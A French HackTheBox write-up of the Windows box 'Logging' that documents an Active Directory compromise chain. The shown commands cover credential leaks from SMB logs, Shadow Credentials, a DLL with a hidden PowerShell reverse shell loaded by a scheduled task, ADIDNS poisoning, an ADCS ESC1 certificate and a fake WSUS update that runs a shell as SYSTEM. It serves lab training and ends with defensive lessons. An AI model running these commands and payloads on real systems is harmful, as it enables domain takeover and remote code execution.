---
title: "Logging — HackTheBox Writeup"
date: 2026-02-19
description: "Writeup de la box Logging (Medium/Windows) sur HackTheBox : Credential leak via SMB share, Shadow Credentials, DLL sideloading via tâche planifiée, DNS poisoning + ADCS ESC1 + WSUS poisoning."
tags: ["HackTheBox", "HTB", "Medium", "Windows", "Active Directory", "Protected Users", "Shadow Credentials", "DLL Sideloading", "ADIDNS", "ADCS", "ESC1", "WSUS", "Privilege Escalation"]
---
 
## Introduction
 
Logging est une box Windows de difficulté Medium sur HackTheBox. C'est une box *assume breach* qui démarre avec les credentials de `wallace.everette`. Le scénario enchaîne plusieurs primitives Active Directory : un credential leak via un partage SMB de logs, un pivot par Shadow Credentials sur un compte managé, du DLL sideloading via une tâche planifiée vulnérable, et finalement une compromission SYSTEM combinant **DNS poisoning ADIDNS**, **ADCS ESC1** et **WSUS poisoning**. C'est l'enchaînement complet d'une attaque WSUS moderne, du certificat à la livraison de la fake update.
 
**Credentials initiaux** : `wallace.everette / Welcome2026@`
 
---
 
## Reconnaissance
 
### Scan Nmap
 
    PORT     STATE SERVICE
    53/tcp   open  domain
    80/tcp   open  http (IIS 10.0)
    88/tcp   open  kerberos-sec
    135/tcp  open  msrpc
    139/tcp  open  netbios-ssn
    389/tcp  open  ldap (logging.htb, DC01.logging.htb)
    445/tcp  open  microsoft-ds
    464/tcp  open  kpasswd5
    593/tcp  open  ncacn_http
    636/tcp  open  ssl/ldap
    3268/tcp open  ldap
    3269/tcp open  ssl/ldap
 
Contrôleur de domaine `DC01.logging.htb`, domaine `logging.htb`. Le `clock skew` est de +7h, à corriger avant toute opération Kerberos.
 
### Énumération SMB
 
    nxc smb 10.129.23.139 -u 'wallace.everette' -p 'Welcome2026@' --shares
 
Deux partages se démarquent au-delà des partages par défaut :
 
- **Logs** (READ) : partage contenant les logs de divers services
- **WSUSTemp** : indique que **WSUS est installé sur le DC**, ce qui sera déterminant pour la phase finale
### Credential leak dans le share Logs
 
On récupère récursivement le contenu du partage et on cherche des artefacts de configuration :
 
    smbget -R smb://10.129.23.139/Logs -U 'logging.htb/wallace.everette%Welcome2026@'
    grep -ri "BindPass" .
 
Dans `IdentitySync_Trace_20260219.log` :
 
    BindUser: "LOGGING\svc_recovery"
    BindPass: "Em3rg3ncyPa$$2025"
 
Le mot de passe apparaît en clair dans la trace. Une tentative directe échoue cependant : le mot de passe a vraisemblablement été rotaté pour l'année en cours. On essaye des variations triviales en incrémentant l'année :
 
    for pwd in 'Em3rg3ncyPa$$2025' 'Em3rg3ncyPa$$2026'; do
      getTGT.py "logging.htb/svc_recovery:$pwd" -dc-ip 10.129.23.139
    done
 
> 💡 La rotation de mot de passe par incrément trivial (changement d'année, de mois, ajout d'un `!` à la fin) est un anti-pattern courant et largement exploité. Quand un mot de passe historique fuit, tester ses variations annuelles est systématique.
 
Le mot de passe valide est `Em3rg3ncyPa$$2026`.
 
---
 
## Foothold
 
### Authentification svc_recovery et Protected Users
 
Une tentative d'authentification NTLM échoue : `svc_recovery` est membre du groupe **Protected Users**, ce qui désactive NTLM et impose Kerberos.
 
> 💡 Le groupe **Protected Users** (introduit avec Windows Server 2012 R2) applique plusieurs durcissements aux comptes membres : pas d'authentification NTLM, pas de cache de credentials, pas de DES/RC4 pour Kerberos, durée de vie du TGT limitée à 4 heures. C'est une bonne pratique de sécurité, mais qui ne bloque que les protocoles legacy. Kerberos reste pleinement utilisable.
 
On obtient un TGT Kerberos :
 
    getTGT.py 'logging.htb/svc_recovery:Em3rg3ncyPa$$2026' -dc-ip 10.129.23.139
    export KRB5CCNAME=$PWD/svc_recovery.ccache
 
### Collecte BloodHound
 
    bloodhound-python -u 'svc_recovery' -p 'Em3rg3ncyPa$$2026' \
      -d logging.htb -ns 10.129.23.139 -c All --zip
 
![BloodHound : chemin svc_recovery vers MSA_HEALTH$](/images/logging-bloodhound-svc-recovery.png)
 
L'analyse révèle que `svc_recovery` dispose d'un **GenericWrite** sur le compte `MSA_HEALTH$`. Ce droit permet entre autres de modifier l'attribut `msDS-KeyCredentialLink`, ce qui ouvre la voie à une attaque de type **Shadow Credentials**.
 
### Pivot vers MSA_HEALTH$ : Shadow Credentials
 
> 💡 Le **Shadow Credentials** (alias *PKINIT abuse*) consiste à ajouter une `KeyCredential` (paire de clés publique/privée) sur un compte cible via l'attribut `msDS-KeyCredentialLink`. Une fois la clé publique enregistrée, on peut s'authentifier auprès du KDC via PKINIT (la variante par certificat de Kerberos) avec la clé privée, et obtenir un TGT pour le compte cible.
 
On exploite le `GenericWrite` via bloodyAD :
 
    export KRB5CCNAME=$PWD/svc_recovery.ccache
 
    bloodyAD --host dc01.logging.htb -d logging.htb \
      -u svc_recovery -k \
      add shadowCredentials 'MSA_HEALTH$'
 
    [+] KeyCredential generated
    [+] TGT stored in ccache file msa_health_jN.ccache
    NT: 603fc24ee01a9409f83c9d1d701485c5
 
bloodyAD enchaîne automatiquement l'ajout de la KeyCredential, l'authentification PKINIT, et l'extraction du hash NT du compte via UnPAC-the-Hash.
 
On vérifie l'accès du compte machine via WinRM :
 
    evil-winrm -i dc01.logging.htb -u 'MSA_HEALTH$' -H 603fc24ee01a9409f83c9d1d701485c5
 
`MSA_HEALTH$` est membre du groupe **Remote Management Users**, ce qui autorise l'accès WinRM.
 
---
 
## User
 
### Découverte de la tâche planifiée vulnérable
 
Une fois sur le DC en tant que `MSA_HEALTH$`, on inventorie les tâches planifiées et les services. On identifie :
 
    Tâche      : UpdateChecker Agent
    Exécute    : C:\Program Files\UpdateMonitor\UpdateMonitor.exe 500 /scan=3 /autofix=true
    Compte     : LOGGING\jaylee.clifton (LogonType=Password)
    Intervalle : toutes les 3 minutes
 
### Analyse du binaire UpdateMonitor.exe
 
Le binaire .NET (8 KB) effectue les actions suivantes :
 
1. Vérifie l'existence du fichier `C:\ProgramData\UpdateMonitor\Settings_Update.zip`
2. Si présent, extrait le ZIP vers `C:\Program Files\UpdateMonitor\bin\`
3. Charge la DLL `settings_update.dll` via `LoadLibrary`
4. Appelle l'export `PreUpdateCheck()`
L'analyse des ACLs révèle le point faible :
 
    C:\ProgramData\UpdateMonitor : BUILTIN\Users → Write
 
Le compte `MSA_HEALTH$` peut donc déposer une archive arbitraire dans ce répertoire, qui sera extraite et chargée par la tâche tournant sous `jaylee.clifton`. C'est un cas d'école de **DLL sideloading** via tâche planifiée privilégiée.
 
### Génération de la DLL malveillante
 
On crée une DLL Windows exposant l'export `PreUpdateCheck` qui déclenche un reverse shell PowerShell :
 
    cat > evil.c <<'EOF'
    #include <windows.h>
 
    void launch_shell() {
        system("cmd.exe /c powershell -nop -w hidden -e <BASE64_REVSHELL>");
    }
 
    __declspec(dllexport) void PreUpdateCheck() { launch_shell(); }
 
    BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID l) {
        if (r == DLL_PROCESS_ATTACH) launch_shell();
        return TRUE;
    }
    EOF
 
    i686-w64-mingw32-gcc -shared -o settings_update.dll evil.c -lws2_32
    zip Settings_Update.zip settings_update.dll
 
Le déclenchement est doublé sur `DllMain` (au chargement) et `PreUpdateCheck` (l'export attendu) pour maximiser les chances de déclenchement.
 
### Déploiement du payload
 
Depuis la session `evil-winrm` en tant que `MSA_HEALTH$` :
 
    cd C:\ProgramData\UpdateMonitor\
    upload /home/chicos/htb/logging/Settings_Update.zip
 
Dans les 3 minutes suivantes, la tâche planifiée s'exécute, charge la DLL et déclenche le reverse shell sous l'identité `jaylee.clifton`.
 
🚩 **User flag obtenu** dans `C:\Users\jaylee.clifton\Desktop\user.txt`.
 
---
 
## Privilege Escalation
 
### Cartographie du contexte WSUS
 
`jaylee.clifton` est membre du groupe **IT**, qui dispose de plusieurs privilèges intéressants :
 
- **Enrollment rights** sur le template ADCS `UpdateSrv` (configuration ESC1)
- **Full Control** sur `C:\Program Files\UpdateMonitor\`
Par ailleurs, le registre du DC pointe vers `https://wsus.logging.htb:8531` comme serveur WSUS, mais ce hostname **n'existe pas en DNS**. C'est l'élément déclencheur de la chaîne d'attaque finale.
 
> 💡 **WSUS poisoning** : Windows Server Update Services distribue des mises à jour signées par Microsoft, mais une fois qu'un client fait confiance à un serveur WSUS, celui-ci peut **livrer des binaires arbitraires non signés** comme updates. La seule condition d'authenticité côté serveur est la validation du certificat TLS, donc faire pointer le client vers son propre serveur WSUS et présenter un certificat valide suffit pour exécuter du code en SYSTEM sur tous les clients.
 
L'absence de record DNS pour `wsus.logging.htb` est l'opportunité : on peut le créer nous-mêmes via **ADIDNS poisoning**, et tout le reste s'enchaîne.
 
### Étape 1 : DNS Poisoning via ADIDNS
 
Tout utilisateur authentifié peut créer des records dans la zone DNS intégrée à AD (ADIDNS), à condition que le record n'existe pas déjà. On crée le record `wsus` pointant vers notre IP attaquante avec [krbrelayx](https://github.com/dirkjanm/krbrelayx) :
 
    cd ~/htb/logging/krbrelayx
 
    python3 dnstool.py -u 'logging.htb\MSA_HEALTH$' \
      -p 'aad3b435b51404eeaad3b435b51404ee:603fc24ee01a9409f83c9d1d701485c5' \
      -r wsus -a add -d 10.10.15.64 \
      -dns-ip 10.129.23.139 dc01.logging.htb
 
    nslookup wsus.logging.htb 10.129.23.139
    > 10.10.15.64
 
### Étape 2 : Certificat valide via ADCS ESC1
 
Le template ADCS `UpdateSrv` est vulnérable à **ESC1** : il a `Enrollee Supplies Subject = True` et est délivrable au groupe **IT**. On peut donc demander un certificat avec un sujet arbitraire, incluant le SAN `wsus.logging.htb` qui sera reconnu comme valide par le DC.
 
> 💡 **ESC1** est la première et la plus simple des vulnérabilités ADCS classifiées par SpecterOps. Elle requiert trois conditions sur un template : `Client Authentication` (ou équivalent) dans les EKUs, `Enrollee Supplies Subject = True`, et un droit d'enrôlement pour l'attaquant. Le résultat est une usurpation arbitraire d'identité côté Kerberos via PKINIT, ou ici, un certificat TLS de confiance pour n'importe quel hostname.
 
Pour bénéficier d'une session Kerberos avec une vraie session key (nécessaire pour `certipy -k`), on extrait un TGT via `Rubeus tgtdeleg` depuis la session jaylee :
 
    C:\Temp\Rubeus.exe tgtdeleg /nowrap
 
Puis on convertit le `.kirbi` en `.ccache` côté Linux :
 
    cat > convert_ticket.py <<'EOF'
    from impacket.krb5.ccache import CCache
    import sys
    ccache = CCache.loadKirbiFile(sys.argv[1])
    ccache.saveFile(sys.argv[2])
    EOF
 
    python3 convert_ticket.py jaylee.kirbi jaylee.ccache
    export KRB5CCNAME=$PWD/jaylee.ccache
 
Demande du certificat avec [Certipy](https://github.com/ly4k/Certipy) :
 
    certipy req \
      -u 'jaylee.clifton@logging.htb' \
      -k -no-pass \
      -target dc01.logging.htb \
      -ca 'logging-DC01-CA' \
      -template 'UpdateSrv' \
      -subject 'CN=wsus.logging.htb' \
      -dns 'wsus.logging.htb' \
      -dc-ip 10.129.23.139
 
On obtient `wsus.pfx`, signé par la CA du domaine donc trusté nativement par le DC. On extrait le certificat et la clé pour socat :
 
    openssl pkcs12 -in wsus.pfx -nocerts -nodes -out wsus-key.pem -passin pass:
    openssl pkcs12 -in wsus.pfx -nokeys -clcerts -out wsus-cert.pem -passin pass:
 
### Étape 3 : Faux serveur WSUS
 
L'objectif est de présenter au DC un serveur WSUS HTTPS valide qui livre une fake update exécutant `PsExec64.exe` avec un payload arbitraire.
 
> ⚠️ La combinaison `pywsus + socat` ne fonctionne pas pour cette box : le DC rejette les updates à l'étape `SyncUpdates`. La bibliothèque [wsuks](https://github.com/NeffIsBack/wsuks) gère correctement le protocole et est requise ici.
 
On configure wsuks pour servir directement en HTTPS avec notre certificat ADCS :
 
    sudo /usr/local/bin/wsuks \
      --serve-only \
      --tls-cert /home/chicos/htb/logging/wsus-combined.pem \
      -e /home/chicos/htb/logging/PsExec64.exe \
      -c "-accepteula -s C:\Temp\shell.exe" \
      -I tun0
 
Un listener écoute en parallèle pour réceptionner le shell SYSTEM :
 
    rlwrap nc -lvnp 4446
 
### Étape 4 : Déclenchement
 
Depuis la session `jaylee` sur le DC, on force la recherche de mises à jour :
 
    usoclient StartScan
 
Le DC :
 
1. Résout `wsus.logging.htb` vers notre IP (record ADIDNS)
2. Initie une connexion HTTPS sur le port 8531
3. Valide le certificat (signé par sa propre CA via le template ESC1)
4. Reçoit une fake update servie par wsuks
5. Télécharge et exécute `PsExec64.exe -accepteula -s C:\Temp\shell.exe` **en tant que SYSTEM**
Le reverse shell SYSTEM remonte sur le port 4446.
 
🚩 **Root flag obtenu** dans `C:\Users\toby.brynleigh\Desktop\root.txt`.
 
---
 
## Conclusion
 
Cette box Medium est un cas d'école de chaîne d'attaque Active Directory moderne, particulièrement représentative des attaques WSUS qui sont devenues un sujet majeur en 2025 :
 
1. **Credential leak SMB** : récupération d'un mot de passe historique (`2025`) dans un log et devinette par incrément (`2026`)
2. **Protected Users + Shadow Credentials** : obtention d'un TGT Kerberos puis abus du `GenericWrite` pour récupérer le hash NT de `MSA_HEALTH$` via PKINIT
3. **DLL sideloading via tâche planifiée** : drop d'un ZIP contenant une DLL piégée dans un répertoire writable, déclenché par une tâche tournant sous un compte privilégié
4. **ADIDNS poisoning** : création d'un record DNS manquant dans la zone intégrée à AD pour rediriger le DC vers notre serveur
5. **ADCS ESC1** : émission d'un certificat TLS arbitraire signé par la CA du domaine, donc nativement trusté
6. **WSUS poisoning** : livraison d'une fake update signée TLS (mais pas signée Microsoft) pour exécuter du code en SYSTEM
Points clés à retenir :
 
- Tout mot de passe historique qui fuit dans des logs doit être considéré comme une compromission présente : la rotation par incrément trivial est généralisée
- Le groupe **Protected Users** ne protège pas contre Kerberos ni contre Shadow Credentials, ce n'est qu'une protection contre les attaques NTLM legacy
- Le `GenericWrite` sur un objet utilisateur ou compte machine équivaut à une compromission du compte via `msDS-KeyCredentialLink`
- Une tâche planifiée tournant sous un compte privilégié et lisant des fichiers dans un répertoire writable par tout utilisateur est une porte d'entrée systématique
- L'ADIDNS est par défaut writable par tout *Authenticated User* pour les records inexistants, les hostnames *manquants* dans une zone AD sont une opportunité d'attaque récurrente
- Un template ADCS avec `Enrollee Supplies Subject = True` ouvert à un groupe non admin transforme la CA du domaine en machine à émettre des certificats arbitraires
- WSUS ne valide que le certificat TLS du serveur de mise à jour, pas la signature Microsoft des updates, ce qui en fait une primitive d'exécution SYSTEM dès que les trois éléments précédents sont réunis